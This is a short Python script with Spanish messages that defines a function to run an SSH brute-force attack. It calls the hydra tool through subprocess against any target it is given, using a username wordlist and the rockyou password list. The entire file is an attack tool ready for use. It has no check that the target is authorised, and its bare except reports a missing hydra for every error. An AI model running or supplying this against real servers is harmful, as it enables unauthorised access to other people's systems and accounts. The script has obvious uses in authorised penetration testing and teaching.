import subprocess


def ejecutar_bruteforce_ssh(target):

    print("\n[+] Iniciando ataque de fuerza bruta SSH\n")

    try:

        subprocess.run([
            "hydra",
            "-L",
            "/usr/share/wordlists/usernames.txt",
            "-P",
            "/usr/share/wordlists/rockyou.txt",
            f"ssh://{target}"
        ])

    except:

        print("[!] hydra no está instalado")
